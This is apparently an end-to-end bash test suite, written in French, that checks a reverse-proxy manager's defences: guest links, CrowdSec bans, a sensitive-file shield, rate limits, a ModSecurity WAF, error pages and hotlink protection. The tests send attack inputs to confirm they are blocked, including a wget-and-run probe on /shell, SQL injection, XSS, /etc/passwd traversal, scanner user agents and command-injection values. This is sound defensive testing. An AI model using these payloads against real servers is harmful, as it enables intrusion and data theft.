PRIV=$(hid prive.test.lan)
check "lien : « pour qui » et durée validés" '{ [[ $(api POST /api/proxy-hosts/$PRIV/links "{\"hours\":24}") == *"pour qui"* ]]; } && { [[ $(api POST /api/proxy-hosts/$PRIV/links "{\"label\":\"x\",\"hours\":5}") == *"Durée invalide"* ]]; }'
LNK=$(api POST /api/proxy-hosts/$PRIV/links '{"label":"Marie","hours":24,"maxUses":1}')
LURL=$(echo "$LNK" | node -pe "JSON.parse(require('fs').readFileSync(0)).url"); LPATH=${LURL#http://prive.test.lan}; LID=$(echo "$LNK" | node -pe "JSON.parse(require('fs').readFileSync(0)).id")
check "lien créé (adresse /.rpm-access/…)" '[[ $LURL == http://prive.test.lan/.rpm-access/* ]]'
check "sans lien : pays refusé, mot de passe demandé" '[[ $(from $FR prive.test.lan /x) == 403 && $(curl -s -o /dev/null -w "%{http_code}" --resolve prive.test.lan:80:127.0.0.1 http://prive.test.lan/x) == 401 ]]'
check "activation depuis un pays bloqué → cookie et redirection" '[[ $(fetchp $FR prive.test.lan $LPATH /dev/null /tmp/e2e/guest.jar) == 302 ]] && grep -q rpm_guest /tmp/e2e/guest.jar'
check "invité : servi sans mot de passe, pays ni défi" '[[ $(curl -s -o /dev/null -w "%{http_code}" -b /tmp/e2e/guest.jar --interface $FR --resolve prive.test.lan:80:$FR http://prive.test.lan/docs) == 200 ]]'
check "lien sur 1 appareil : 2e refusé, 1er rouvre, utilisations comptées" '{ [[ $(fetchp $BE prive.test.lan $LPATH /tmp/e2e/l2.html) == 410 ]] && grep -q "déjà utilisé" /tmp/e2e/l2.html; } && { [[ $(curl -s -o /dev/null -w "%{http_code}" -b /tmp/e2e/guest.jar --interface $FR --resolve prive.test.lan:80:$FR "http://prive.test.lan$LPATH") == 302 ]]; } && { [[ $(api GET /api/proxy-hosts/$PRIV/links) == *"\"uses\":1"*"\"state\":\"used\""* ]]; }'
check "liens : faux cookie, jeton inconnu ou d un autre hôte refusés" '{ [[ $(curl -s -o /dev/null -w "%{http_code}" -b "rpm_guest=abc" --interface $FR --resolve prive.test.lan:80:$FR http://prive.test.lan/) == 403 ]]; } && { [[ $(fetchp $FR prive.test.lan /.rpm-access/inexistant /tmp/e2e/l3.html) == 410 ]] && grep -q "Lien invalide" /tmp/e2e/l3.html; } && { [[ $(curl -s -o /dev/null -w "%{http_code}" --resolve chal.test.lan:80:127.0.0.1 "http://chal.test.lan$LPATH") != 302 ]]; }'
TRO=$(api POST /api/tokens '{"name":"Lecture e2e liens","readOnly":true}' | grep -o '"token":"rpm_[^"]*"' | cut -d'"' -f4)
check "lecteur : liens visibles sans adresse, création interdite" '{ [[ $(curl -s -H "Authorization: Bearer $TRO" $ADMIN/api/proxy-hosts/$PRIV/links) == *"\"url\":null"* ]]; } && { [[ $(curl -s -o /dev/null -w "%{http_code}" -H "Authorization: Bearer $TRO" -H "content-type: application/json" -d "{\"label\":\"x\"}" $ADMIN/api/proxy-hosts/$PRIV/links) == 403 ]]; }'
check "hôte : nombre de liens actifs affiché" '[[ $(api GET /api/proxy-hosts) == *"\"accessLinksActive\":1"* ]]'
api DELETE /api/proxy-hosts/$PRIV/links/$LID >/dev/null
check "lien révoqué : accès coupé, page claire" '{ [[ $(curl -s -o /dev/null -w "%{http_code}" -b /tmp/e2e/guest.jar --interface $FR --resolve prive.test.lan:80:$FR http://prive.test.lan/docs) == 403 ]]; } && { [[ $(fetchp $FR prive.test.lan $LPATH /tmp/e2e/l4.html) == 410 ]] && grep -q "Lien révoqué" /tmp/e2e/l4.html; }'
SSOID=$(hid sso.test.lan)
LS=$(api POST /api/proxy-hosts/$SSOID/links '{"label":"Ami","hours":1,"maxUses":0}' | node -pe "JSON.parse(require('fs').readFileSync(0)).url")
check "SSO intégré (Authelia) : invité servi sans session" 'curl -s -o /dev/null -c /tmp/e2e/g2.jar $RS "$LS"; [[ $(curl -s -o /dev/null -w "%{http_code}" -b /tmp/e2e/g2.jar $RS http://sso.test.lan/x) == 200 && $(curl -s -o /dev/null -w "%{http_code}" $RS http://sso.test.lan/x) == 302 ]]'
ALL=$(api POST /api/access-lists '{"name":"IP et mot de passe","satisfyAny":false,"items":[{"username":"a","password":"secret123"}],"clients":[{"directive":"allow","address":"192.168.0.0/16"}]}' | node -pe "JSON.parse(require('fs').readFileSync(0)).id")
api PUT /api/proxy-hosts/$PRIV "{\"domains\":\"prive.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"accessListId\":$ALL}" >/dev/null
check "liste « IP ET mot de passe » : liens refusés avec explication" '[[ $(api POST /api/proxy-hosts/$PRIV/links "{\"label\":\"x\"}") == *"au moins une condition"* ]]'
check "suppression de l hôte : ses liens aussi" 'api DELETE /api/proxy-hosts/$PRIV >/dev/null; ! grep -q "\"hostId\":$PRIV," $DATA/db.json'
api DELETE /api/proxy-hosts/$CHAL >/dev/null

echo "== Sonde sur le site par défaut (/shell, /includes/…)"
from $PR inconnu.test.lan "/shell?cd+/tmp;wget+http://x/m.sh" >/dev/null
for i in $(seq 1 30); do grep -q "$PR 1;" $NG/crowdsec/bans.conf 2>/dev/null && break; sleep 0.3; done
check "/shell sur une adresse inconnue : banni dès la première sonde" '[[ $(api GET /api/crowdsec | node -pe "JSON.parse(require(\"fs\").readFileSync(0)).decisions.find(d=>d.ip===\"$PR\")?.scenario") == unknown-host-probe ]]'
D1=$(api GET /api/proxy-hosts | node -pe "JSON.parse(require('fs').readFileSync(0)).find(h=>h.enabled!==false&&!h.forceSsl).domains[0]")
check "puis refusé sur les vrais sites ($D1)" 'attends "[[ \$(from $PR $D1 /) == 403 ]]"'
PRID=$(api GET /api/crowdsec | node -pe "(JSON.parse(require('fs').readFileSync(0)).decisions.find(d=>d.ip==='$PR')||{}).id")
[[ -n $PRID && $PRID != undefined ]] && api DELETE /api/crowdsec/decisions/$PRID >/dev/null
echo "== Bouclier CrowdSec (blocage immédiat)"
api POST /api/proxy-hosts '{"domains":"shield.test.lan","forwardHost":"127.0.0.1","forwardPort":9000}' >/dev/null
SHID=$(hid shield.test.lan)
check "fichiers sensibles refusés (variantes) sans faux positif" '{ [[ $(from $FR shield.test.lan /.env) == 403 ]]; } && { [[ $(from $FR shield.test.lan /.ENV) == 403 && $(from $FR shield.test.lan "/%2e%65nv") == 403 && $(from $FR shield.test.lan /app/.git/config) == 403 && $(from $FR shield.test.lan /wp-config.php.bak) == 403 ]]; } && { [[ $(from $BE shield.test.lan /user/repo.git/info/refs) == 200 && $(from $BE shield.test.lan /environment) == 200 && $(from $BE shield.test.lan /env.js) == 200 ]]; }'
check "outil d attaque (User-Agent) refusé" '[[ $(curl -s -o /dev/null -w "%{http_code}" -A "Mozilla/5.0 (compatible; Nuclei)" --interface $BE --resolve shield.test.lan:80:$BE http://shield.test.lan/) == 403 ]]'
check "cause enregistrée (sensitive, scanner)" 'sleep 0.3; grep -q "\"/.env\".*\[Block sensitive\]" $RPM_LOG_DIR/proxy-host-${SHID}_access.log && grep -q "\[Block scanner\]" $RPM_LOG_DIR/proxy-host-${SHID}_access.log'
waitfrom() { for i in $(seq 1 30); do [[ $(from $1 $2 $3) == "$4" ]] && return 0; sleep 0.5; done; return 1; }
check "CrowdSec bannit ensuite l adresse" 'waitfrom $FR shield.test.lan /index.html 403; [[ $(from $FR shield.test.lan /index.html) == 403 ]] && [[ $(api GET /api/crowdsec) == *"\"ip\":\"$FR\""* ]]'
for d in $(api GET /api/crowdsec | node -pe "JSON.parse(require('fs').readFileSync(0)).decisions.filter(d=>['$FR','$BE'].includes(d.ip)).map(d=>d.id).join(' ')"); do api DELETE /api/crowdsec/decisions/$d >/dev/null; done; sleep 2
api PUT /api/crowdsec/settings '{"shield":{"sensitive":true,"scanners":true,"allowPaths":"/exports/backup.sql"}}' >/dev/null
check "chemin autorisé malgré tout" 'waitfrom $BE shield.test.lan /exports/backup.sql 200 && [[ $(from $BE shield.test.lan /exports/backup.sql) == 200 && $(from $BE shield.test.lan /autre/backup.sql) == 403 ]]'
api PUT /api/crowdsec/settings "{\"whitelist\":\"$BE\"}" >/dev/null
check "liste blanche jamais concernée" '[[ $(from $BE shield.test.lan /.env) == 200 ]]'
api PUT /api/crowdsec/settings '{"whitelist":"","mode":"simulation"}' >/dev/null
check "mode simulation : pas de blocage immédiat" '[[ $(from $BE shield.test.lan /.git/HEAD) == 200 ]]'
api PUT /api/crowdsec/settings '{"mode":"ban","shield":{"sensitive":false,"scanners":false}}' >/dev/null
check "bouclier désactivé : requête transmise" '[[ $(from $BE shield.test.lan /.htpasswd) == 200 ]]'
check "chemin autorisé invalide refusé" '[[ $(api PUT /api/crowdsec/settings "{\"shield\":{\"allowPaths\":\"pas un chemin\"}}") == *"chemin autorisé"* ]]'
api PUT /api/crowdsec/settings '{"shield":{"sensitive":true,"scanners":true,"allowPaths":""}}' >/dev/null
# Nettoyage : les détections arrivent en différé (lecture des journaux), on débloque jusqu'à ce que tout soit servi
clearbans() {
  sleep 4
  for i in $(seq 1 20); do
    for d in $(api GET /api/crowdsec | node -pe "JSON.parse(require('fs').readFileSync(0)).decisions.filter(d=>['$FR','$BE'].includes(d.ip)).map(d=>d.id).join(' ')"); do api DELETE /api/crowdsec/decisions/$d >/dev/null; done
    sleep 1
    [[ $(from $BE shield.test.lan /ok) == 200 && $(from $FR shield.test.lan /ok) == 200 ]] && break
  done
}
clearbans
echo "== CrowdSec par hôte"
CSH='"domains":"cshote.test.lan","forwardHost":"127.0.0.1","forwardPort":9000'
api POST /api/proxy-hosts "{$CSH}" >/dev/null; CSID=$(hid cshote.test.lan)
csput() { api PUT /api/proxy-hosts/$CSID "{$CSH,\"crowdsec\":$1}"; }
check "hôte : protégé par défaut" '[[ $(api GET /api/proxy-hosts/$CSID) == *"\"crowdsec\":{\"enabled\":true"* && $(from $BE cshote.test.lan /.env) == 403 ]]'
csput '{"enabled":true,"excludePaths":"/api/"}' >/dev/null; waitfrom $BE cshote.test.lan /api/.env 200
check "chemin exclu : servi, le reste toujours refusé, sans contournement par .." '[[ $(from $BE cshote.test.lan /api/.env) == 200 && $(from $BE cshote.test.lan /.env) == 403 && $(curl -s --path-as-is -o /dev/null -w "%{http_code}" --interface $BE --resolve cshote.test.lan:80:$BE http://cshote.test.lan/api/../.env) == 403 ]]'
clearbans
csput '{"enabled":true,"excludeScenarios":["sensitive-files"]}' >/dev/null; waitfrom $BE cshote.test.lan /.env 200
check "détection exclue : fichiers sensibles servis, outil d attaque refusé" '[[ $(from $BE cshote.test.lan /.env) == 200 && $(curl -s -o /dev/null -w "%{http_code}" -A sqlmap/1.7 --interface $BE --resolve cshote.test.lan:80:$BE http://cshote.test.lan/) == 403 ]]'
csput "{\"enabled\":true,\"excludeIps\":\"$BE\"}" >/dev/null
api POST /api/crowdsec/decisions "{\"ip\":\"$BE\",\"minutes\":5}" >/dev/null; api POST /api/crowdsec/decisions "{\"ip\":\"$FR\",\"minutes\":5}" >/dev/null
waitfrom $FR cshote.test.lan / 403; waitfrom $BE open.test.lan / 403
check "adresse exclue : servie sur cet hôte malgré son bannissement, les autres refusées" '[[ $(from $BE cshote.test.lan /) == 200 && $(from $FR cshote.test.lan /) == 403 && $(from $BE open.test.lan /) == 403 ]]'
csput '{"enabled":false}' >/dev/null; waitfrom $FR cshote.test.lan / 200
check "protection désactivée : clients bannis servis sur cet hôte seulement" '[[ $(from $FR cshote.test.lan /) == 200 && $(from $FR cshote.test.lan /.env) == 200 && $(from $FR open.test.lan /) == 403 ]]'
check "modification sans le champ (ancien client) : réglage conservé" '[[ $(api PUT /api/proxy-hosts/$CSID "{$CSH}") != *"\"error\""* && $(api GET /api/proxy-hosts/$CSID) == *"\"crowdsec\":{\"enabled\":false"* ]]'
check "exclusions invalides refusées" '[[ $(csput "{\"excludeIps\":\"1.2.3.4; rm\"}") == *"adresse exclue invalide"* && $(csput "{\"excludeIps\":\"0.0.0.0/0\"}") == *"tout Internet"* && $(csput "{\"excludePaths\":\"pas un chemin\"}") == *"chemin exclu invalide"* ]]'
api DELETE /api/proxy-hosts/$CSID >/dev/null
clearbans
api DELETE /api/proxy-hosts/$SHID >/dev/null; sleep 1

echo "== Limitation de débit"
burstn() { local ok=0 n429=0; for i in $(seq 1 $4); do c=$(from $1 $2 $3); [[ $c == 429 ]] && n429=$((n429+1)) || ok=$((ok+1)); done; echo "$ok/$n429"; }
api POST /api/proxy-hosts '{"domains":"rl.test.lan","forwardHost":"127.0.0.1","forwardPort":9000,"rateLimit":{"mode":"global","loginPaths":"/login\n/wp-login.php","loginPerMin":5}}' >/dev/null
RLID=$(hid rl.test.lan)
check "réglages invalides refusés" '[[ $(api PUT /api/settings/ratelimit "{\"mode\":\"on\",\"rps\":0}") == *"entre 1 et 1000"* && $(api PUT /api/proxy-hosts/$RLID "{\"domains\":\"rl.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"rateLimit\":{\"mode\":\"custom\",\"rps\":5000}}") == *"entre 1 et 1000"* ]]'
check "gestionnaire : règle globale réservée aux administrateurs" '[[ $(as $JM PUT /api/settings/ratelimit "{\"mode\":\"on\"}") == 403 ]]'
check "pages de connexion : 4 essais puis 429, reste du site non concerné" '{ [[ $(burstn $FR rl.test.lan /login 8) == "4/4" ]]; } && { [[ $(burstn $FR rl.test.lan /accueil 15) == "15/0" ]]; }'
api PUT /api/settings/ratelimit '{"mode":"on","rps":5,"burst":10}' >/dev/null
check "règle globale : rafale puis 429 (compté), réseau local jamais limité" '{ sleep 2; RB=$(burstn $BE rl.test.lan /page 20); (( ${RB%/*} >= 11 && ${RB%/*} <= 13 && ${RB#*/} >= 7 )); } && { [[ $(for i in $(seq 1 25); do curl -s -o /dev/null -w "%{http_code}\n" --resolve rl.test.lan:80:127.0.0.1 http://rl.test.lan/x; done | grep -c 429) == 0 ]]; } && { sleep 0.5; [[ $(api GET "/api/dashboard/stats?range=24h&fresh=1") == *"\"cause\":\"ratelimit\""* ]]; }'
api PUT /api/proxy-hosts/$RLID '{"domains":"rl.test.lan","forwardHost":"127.0.0.1","forwardPort":9000,"rateLimit":{"mode":"custom","rps":50,"burst":100}}' >/dev/null
check "limite propre à l hôte (plus large)" 'sleep 2; [[ $(burstn $BE rl.test.lan /page 30) == "30/0" ]]'
api PUT /api/proxy-hosts/$RLID '{"domains":"rl.test.lan","forwardHost":"127.0.0.1","forwardPort":9000,"rateLimit":{"mode":"off"}}' >/dev/null
check "hôte exclu de la règle globale" 'sleep 1; [[ $(burstn $FR rl.test.lan /page 30) == "30/0" ]] && [[ $(api GET /api/settings) == *"\"rateLimitExcluded\":[\"rl.test.lan\"]"* ]]'
api PUT /api/settings/ratelimit '{"mode":"off"}' >/dev/null; api DELETE /api/proxy-hosts/$RLID >/dev/null

echo "== Pare-feu applicatif (ModSecurity + OWASP CRS)"
lanr() { curl -s -o /dev/null -w "%{http_code}" --resolve $1:80:127.0.0.1 "http://$1$2"; }
SQLI="/page?id=1%27%20OR%20%271%27%3D%271"; XSS="/?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E"
check "module disponible (ModSecurity + CRS)" '[[ $(api GET /api/waf/global) == *"\"available\":true"* ]]'
api POST /api/proxy-hosts '{"domains":"waf.test.lan","forwardHost":"127.0.0.1","forwardPort":9000,"waf":{"mode":"block"}}' >/dev/null
WID=$(hid waf.test.lan)
waf_bloque() { [[ $(api GET "/api/waf?host=$WID") == *"\"blocked\":true"*"\"id\":\"942100\""* ]]; }
waf_signale() { [[ $(api GET "/api/waf?host=$WID") == *"\"status\":200"* ]]; }
check "WAF blocage : requête normale servie, attaques refusées, alertes lues" '{ [[ $(lanr waf.test.lan "/page?q=bonjour") == 200 ]]; } && { [[ $(lanr waf.test.lan "$SQLI") == 403 && $(lanr waf.test.lan "$XSS") == 403 && $(lanr waf.test.lan "/?f=../../../../etc/passwd") == 403 ]]; } && attends waf_bloque'
api PUT /api/proxy-hosts/$WID '{"domains":"waf.test.lan","forwardHost":"127.0.0.1","forwardPort":9000,"waf":{"mode":"detect"}}' >/dev/null
check "surveillance : attaque servie mais signalée" '[[ $(lanr waf.test.lan "$SQLI&s=2") == 200 ]] && attends waf_signale'
api PUT /api/proxy-hosts/$WID '{"domains":"waf.test.lan","forwardHost":"127.0.0.1","forwardPort":9000,"waf":{"mode":"block","excludePaths":"/api/"}}' >/dev/null
check "chemin non analysé" '[[ $(lanr waf.test.lan "/api/x?id=1%27%20OR%20%271%27%3D%271") == 200 && $(lanr waf.test.lan "$SQLI") == 403 ]]'
check "exclusion d une règle depuis une alerte, numéro invalide refusé" '{ [[ $(api POST /api/proxy-hosts/$WID/waf/exclude "{\"ruleId\":\"941100\"}") == *"941100"* ]] && grep -q "ctl:ruleRemoveById=941100" $NG/proxy_host/$WID.conf; } && { [[ $(api POST /api/proxy-hosts/$WID/waf/exclude "{\"ruleId\":\"1;Include /etc\"}") == *"invalide"* ]] && [[ $(api PUT /api/proxy-hosts/$WID "{\"domains\":\"waf.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"waf\":{\"mode\":\"block\",\"excludeRules\":\"942100 abc\"}}") == *"invalide"* ]]; }'
api PUT /api/proxy-hosts/$WID '{"domains":"waf.test.lan","forwardHost":"127.0.0.1","forwardPort":9000}' >/dev/null
check "sans réglage : pas de WAF (règle globale désactivée)" '[[ $(lanr waf.test.lan "$SQLI") == 200 ]]'
check "règle globale : gestionnaire refusé, valeurs invalides refusées" '[[ $(as $JM PUT /api/settings/waf "{\"mode\":\"block\"}") == 403 && $(api PUT /api/settings/waf "{\"mode\":\"block\",\"paranoia\":9}") == *"entre 1 et 4"* ]]'
api PUT /api/settings/waf '{"mode":"block","paranoia":1,"threshold":5}' >/dev/null
check "règle globale « bloquer » : tous les hôtes protégés" '[[ $(lanr waf.test.lan "$SQLI") == 403 && $(lanr open.test.lan "$SQLI") == 403 ]]'
check "règle globale : badge dans la liste des hôtes" '[[ $(api GET /api/proxy-hosts) == *"\"wafMode\":\"block\",\"wafSource\":\"global\""* ]]'
api PUT /api/proxy-hosts/$WID '{"domains":"waf.test.lan","forwardHost":"127.0.0.1","forwardPort":9000,"waf":{"mode":"off"}}' >/dev/null
check "hôte exclu de la règle globale" '[[ $(lanr waf.test.lan "$SQLI") == 200 && $(api GET /api/settings) == *"\"wafExcluded\":[\"waf.test.lan\"]"* ]]'
api PUT /api/settings/waf '{"mode":"off"}' >/dev/null; api DELETE /api/proxy-hosts/$WID >/dev/null

echo "== Requêtes bloquées dans les statistiques"
api POST /api/proxy-hosts '{"domains":"blk.test.lan","forwardHost":"127.0.0.1","forwardPort":9000,"geo":{"mode":"deny","countries":["FR"]}}' >/dev/null
BLK=$(hid blk.test.lan)
from $FR blk.test.lan /pays >/dev/null; from $BE blk.test.lan /servi >/dev/null
BDID=$(api POST /api/crowdsec/decisions "{\"ip\":\"$BE\",\"reason\":\"e2e\",\"minutes\":5}" | node -pe "JSON.parse(require('fs').readFileSync(0)).id"); for i in $(seq 1 40); do grep -q "$BE 1;" $NG/crowdsec/bans.conf 2>/dev/null && break; sleep 0.3; done
attends '[[ $(from $BE open.test.lan /attente) == 403 ]]' # sur un autre hôte : les statistiques de blk restent exactes
from $BE blk.test.lan /banni >/dev/null; sleep 0.5
check "journal : causes geo et crowdsec enregistrées, requête servie sans cause, pas d alerte" '{ grep -q "\"/pays\".*\[Block geo\]" $RPM_LOG_DIR/proxy-host-${BLK}_access.log; } && { grep -q "\"/banni\".*\[Block crowdsec\]" $RPM_LOG_DIR/proxy-host-${BLK}_access.log; } && { grep -q "\"/servi\".*\[Block \]" $RPM_LOG_DIR/proxy-host-${BLK}_access.log; } && { ! grep -q "uninitialized \"rpm_block\"" $RPM_LOG_DIR/*_error.log; }'
FB=$(node -e "console.log(encodeURIComponent(JSON.stringify([{field:'host',op:'eq',value:'proxy-host-$BLK'}])))")
check "statistiques : 2 bloquées (pays, CrowdSec) sur 3" '[[ $(api GET "/api/dashboard/stats?range=24h&fresh=1&filters=$FB") == *"\"blocked\":2"*"\"blocks\":["*"\"cause\":\"geo\",\"count\":1"* ]]'
FB2=$(node -e "console.log(encodeURIComponent(JSON.stringify([{field:'host',op:'eq',value:'proxy-host-$BLK'},{field:'block',op:'eq',value:'crowdsec'}])))")
check "filtre Blocage = CrowdSec" '[[ $(api GET "/api/dashboard/stats?range=24h&filters=$FB2") == *"\"label\":\"CrowdSec\""*"\"requests\":1,"* ]]'
FB3=$(node -e "console.log(encodeURIComponent(JSON.stringify([{field:'host',op:'eq',value:'proxy-host-$BLK'},{field:'block',op:'ne',value:'any'}])))")
check "exclure les requêtes bloquées : seule la requête servie reste" '[[ $(api GET "/api/dashboard/stats?range=24h&filters=$FB3") == *"\"requests\":1,"*"\"blocked\":0"* ]]'
check "filtre Blocage : valeur inconnue ignorée" '[[ $(api GET "/api/dashboard/stats?range=24h&filters=$(node -e "console.log(encodeURIComponent(JSON.stringify([{field:\"block\",op:\"eq\",value:\"x\"}])))")") == *"\"filters\":[]"* ]]'
check "domaine inconnu fermé (444) : compté « Hôte inconnu »" 'node --input-type=module -e "import { parseLine } from \"./src/stats.js\"; process.exit(parseLine(\"[12/Dec/2026:21:00:00 +0100] - 444 - GET http x \\\"/boaform/admin\\\" [Client 200.81.182.50] [Length 0] [Gzip -] [Sent-to -] \\\"-\\\" \\\"-\\\"\").block === \"unknown\" ? 0 : 1)"'
live_bloque() { [[ $(api GET /api/live) == *"\"block\":\"crowdsec\""* ]]; }
check "en direct : requête bloquée marquée" 'attends live_bloque'
api DELETE /api/crowdsec/decisions/$BDID >/dev/null; api DELETE /api/proxy-hosts/$BLK >/dev/null; sleep 1

echo "== Pages d erreur, anti-hotlinking, bande passante (par hôte)"
cat > /tmp/e2e/err.html <<'HTML'
<!doctype html><html><body><h1>Service en pause</h1><p>Prix : $0 — l'équipe revient vite \o/</p></body></html>
HTML
FH=$(node -e "console.log(JSON.stringify({domains:'feat.test.lan',forwardHost:'127.0.0.1',forwardPort:9000,tags:['média','test'],errorPage:{enabled:true,codes:[502,503,504],html:require('fs').readFileSync('/tmp/e2e/err.html','utf8')},hotlink:{enabled:true,extensions:'png\nmp4',allowed:'ami.example.org',allowEmpty:true},bandwidth:{enabled:true,mbps:8,burstMb:0,maxConn:2}}))")
FID=$(api POST /api/proxy-hosts "$FH" | grep -o '"id":[0-9]*' | head -1 | cut -d: -f2)
RF="--resolve feat.test.lan:80:127.0.0.1"
ff() { curl -s -o /tmp/e2e/ff.out -w "%{http_code}" $RF "$@"; }
check "hôte avec tags, page d erreur, anti-hotlinking et bande passante créé" '[[ -n $FID ]] && [[ $(api GET /api/proxy-hosts) == *"\"tags\":[\"média\",\"test\"]"* ]]'
check "page d erreur : erreur 503 du service → votre page, code 503 conservé, contenu exact" '[[ $(ff http://feat.test.lan/status/503) == 503 ]] && cmp -s /tmp/e2e/err.html /tmp/e2e/ff.out'
check "page d erreur : code non choisi (500) → réponse du service inchangée" '[[ $(ff http://feat.test.lan/status/500) == 500 && $(cat /tmp/e2e/ff.out) == "erreur 500 du service" ]]'
check "page d erreur : validation (HTML vide, code non prévu ignoré)" '[[ $(api PUT /api/proxy-hosts/$FID "{\"domains\":\"feat.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"errorPage\":{\"enabled\":true,\"html\":\"\",\"codes\":[502]}}") == *"collez le code HTML"* ]]'
check "anti-hotlinking : image demandée depuis un autre site refusée (403)" '[[ $(ff -e https://pirate.example.com/page http://feat.test.lan/photo.png) == 403 ]]'
check "anti-hotlinking : depuis le site lui-même, un site autorisé ou sans Referer → servie" '[[ $(ff -e http://feat.test.lan/ http://feat.test.lan/photo.png) == 200 && $(ff -e https://ami.example.org/x http://feat.test.lan/photo.PNG) == 200 && $(ff http://feat.test.lan/photo.png) == 200 ]]'
check "anti-hotlinking : autre extension non concernée" '[[ $(ff -e https://pirate.example.com/ http://feat.test.lan/page.html) == 200 ]]'
check "anti-hotlinking : site autorisé invalide refusé" '[[ $(api PUT /api/proxy-hosts/$FID "{\"domains\":\"feat.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000,\"hotlink\":{\"enabled\":true,\"extensions\":\"png\",\"allowed\":\"pas un site/\"}}") == *"site autorisé invalide"* ]]'
SPEED=$(curl -s -o /dev/null -w "%{speed_download}" --interface $FR $RF http://feat.test.lan/big?mb=3); SPEED=${SPEED%.*}
check "bande passante : visiteur extérieur bridé à 8 Mbit/s (~1 Mo/s)" '[[ $SPEED -gt 700000 && $SPEED -lt 1300000 ]]'
LSPEED=$(curl -s -o /dev/null -w "%{speed_download}" $RF http://feat.test.lan/big?mb=3); LSPEED=${LSPEED%.*}
check "bande passante : réseau local jamais bridé" '[[ $LSPEED -gt 5000000 ]]'
BWP=(); for i in 1 2 3; do curl -s -o /dev/null --interface $FR $RF http://feat.test.lan/big?mb=3 & BWP+=($!); done; sleep 0.6
C3=$(curl -s -o /dev/null -w "%{http_code}" --interface $FR $RF http://feat.test.lan/); wait "${BWP[@]}"
check "bande passante : au-delà de 2 connexions simultanées par visiteur → 429" '[[ $C3 == 429 ]]'
check "modification sans les nouveaux champs : tags et réglages conservés" '[[ $(api PUT /api/proxy-hosts/$FID "{\"domains\":\"feat.test.lan\",\"forwardHost\":\"127.0.0.1\",\"forwardPort\":9000}") == *"\"tags\":[\"média\",\"test\"]"*"\"hotlink\":{\"enabled\":true"* ]]'

echo "== Page d erreur globale"
cat > /tmp/e2e/glob.html <<'HTML'
<!doctype html><h1>Panne globale</h1><p>$ 'ok' \ fin</p>
HTML
GP=$(node -e "console.log(JSON.stringify({errorPage:{enabled:true,codes:[502,503],html:require('fs').readFileSync('/tmp/e2e/glob.html','utf8')}}))")
check "page globale vide refusée" '[[ $(api PUT /api/settings/general "{\"errorPage\":{\"enabled\":true,\"codes\":[502],\"html\":\"\"}}") == *"collez le code HTML"* ]]'
api PUT /api/settings/general "$GP" >/dev/null
E1=$(api POST /api/proxy-hosts '{"domains":"panne1.test.lan","forwardHost":"127.0.0.1","forwardPort":9}' | grep -o '"id":[0-9]*' | head -1 | cut -d: -f2)
E2=$(api POST /api/proxy-hosts '{"domains":"panne2.test.lan","forwardHost":"127.0.0.1","forwardPort":9,"errorPage":{"enabled":false,"noGlobal":true,"codes":[502],"html":""}}' | grep -o '"id":[0-9]*' | head -1 | cut -d: -f2)
check "page globale : hôte sans page propre → page globale, code 502 conservé" '[[ $(curl -s -o /tmp/e2e/g1.out -w "%{http_code}" --resolve panne1.test.lan:80:127.0.0.1 http://panne1.test.lan/) == 502 ]] && cmp -s /tmp/e2e/glob.html /tmp/e2e/g1.out'
E3=$(api POST /api/proxy-hosts '{"domains":"panne3.test.lan","forwardHost":"127.0.0.1","forwardPort":9000}' | grep -o '"id":[0-9]*' | head -1 | cut -d: -f2)
check "page globale : erreur 503 renvoyée par le service aussi remplacée (code 503)" '[[ $(curl -s -o /tmp/e2e/g3.out -w "%{http_code}" --resolve panne3.test.lan:80:127.0.0.1 http://panne3.test.lan/status/503) == 503 ]] && cmp -s /tmp/e2e/glob.html /tmp/e2e/g3.out'
check "page globale : la page propre d un hôte prime (feat.test.lan)" '[[ $(curl -s -o /tmp/e2e/g4.out -w "%{http_code}" $RF http://feat.test.lan/status/503) == 503 ]] && cmp -s /tmp/e2e/err.html /tmp/e2e/g4.out'
check "page globale : hôte exclu → page nginx d origine" '[[ $(curl -s -o /tmp/e2e/g2.out -w "%{http_code}" --resolve panne2.test.lan:80:127.0.0.1 http://panne2.test.lan/) == 502 ]] && ! cmp -s /tmp/e2e/glob.html /tmp/e2e/g2.out && grep -qi "nginx\|bad gateway" /tmp/e2e/g2.out'
api PUT /api/settings/general '{"errorPage":{"enabled":false,"codes":[502,503],"html":""}}' >/dev/null
check "page globale désactivée : page nginx d origine" '[[ $(curl -s -o /tmp/e2e/g1.out -w "%{http_code}" --resolve panne1.test.lan:80:127.0.0.1 http://panne1.test.lan/) == 502 ]] && ! cmp -s /tmp/e2e/glob.html /tmp/e2e/g1.out'
api DELETE /api/proxy-hosts/$E1 >/dev/null; api DELETE /api/proxy-hosts/$E2 >/dev/null; api DELETE /api/proxy-hosts/$E3 >/dev/null

echo "== Tags et actions groupées"
G1=$(api POST /api/proxy-hosts '{"domains":"g1.test.lan","forwardHost":"127.0.0.1","forwardPort":9000}' | grep -o '"id":[0-9]*' | head -1 | cut -d: -f2)
G2=$(api POST /api/proxy-hosts '{"domains":"g2.test.lan","forwardHost":"127.0.0.1","forwardPort":9000}' | grep -o '"id":[0-9]*' | head -1 | cut -d: -f2)
check "tag invalide refusé" '[[ $(api POST /api/proxy-hosts/bulk "{\"ids\":[$G1],\"action\":\"add-tag\",\"value\":\"<script>\"}") == *"Tag invalide"* ]]'
api POST /api/proxy-hosts/bulk "{\"ids\":[$G1,$G2],\"action\":\"add-tag\",\"value\":\"lot\"}" >/dev/null
api POST /api/proxy-hosts/bulk "{\"ids\":[$G1,$G2],\"action\":\"disable\"}" >/dev/null
check "groupé : tag ajouté et hôtes désactivés (plus servis par l application)" '[[ $(api GET /api/proxy-hosts/$G1) == *"\"tags\":[\"lot\"]"* && $(api GET /api/proxy-hosts/$G1) == *"\"enabled\":false"* && $(api GET /api/proxy-hosts/$G2) == *"\"enabled\":false"* ]] && [[ $(curl -s --resolve g1.test.lan:80:127.0.0.1 http://g1.test.lan/) != *"\"headers\""* ]]'
LID1=$(api GET /api/access-lists | grep -o '"id":[0-9]*' | head -1 | cut -d: -f2)
api POST /api/proxy-hosts/bulk "{\"ids\":[$G1,$G2],\"action\":\"enable\"}" >/dev/null
